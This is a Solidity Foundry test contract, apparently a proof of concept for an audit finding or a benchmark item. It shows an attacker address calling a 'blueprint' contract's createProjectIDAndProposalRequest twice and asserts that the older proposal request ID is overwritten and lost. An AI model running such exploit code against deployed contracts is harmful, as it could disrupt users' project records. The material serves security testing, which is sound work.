// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");

        vm.startPrank(attacker);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(projectA, "base64A", "serverA");
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(projectB, "base64B", "serverB");
        vm.stopPrank();

        // latestProposalRequestID is overwritten as claimed
        assertEq(blueprint.getLatestProposalRequestID(attacker), reqB, "latest not overwritten");

        // Harmful outcome: older proposal request ID should be lost from project info
        (, bytes32 storedReqA, ) = blueprint.getProjectInfo(projectA);
        assertEq(storedReqA, bytes32(0), "older proposal request ID still retrievable");
    }
}
